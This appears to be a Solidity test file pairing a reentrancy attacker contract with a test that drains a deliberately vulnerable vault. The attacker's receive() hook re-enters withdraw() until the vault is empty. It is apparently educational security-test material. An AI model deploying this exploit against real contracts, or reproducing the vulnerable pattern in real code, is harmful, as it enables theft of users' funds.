// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "../vulnerable/VulnerableVault.sol";
import "../secure/SecureVault.sol";

contract ReentrancyAttacker {
    VulnerableVault public target;

    constructor(address _target) {
        target = VulnerableVault(_target);
    }

    function attack() external payable {
        target.deposit{value: msg.value}();
        target.withdraw();
    }

    receive() external payable {
        if (address(target).balance >= 1 ether) {
            target.withdraw();
        }
    }
}

contract VaultSecurityTest {
    function testVulnerableVaultCanBeDrained() public {
        VulnerableVault vault = new VulnerableVault();
        vault.deposit{value: 2 ether}();
        ReentrancyAttacker attacker = new ReentrancyAttacker(address(vault));
        attacker.attack{value: 1 ether}();
        require(address(vault).balance == 0, "Expected vault to be drained");
    }
}
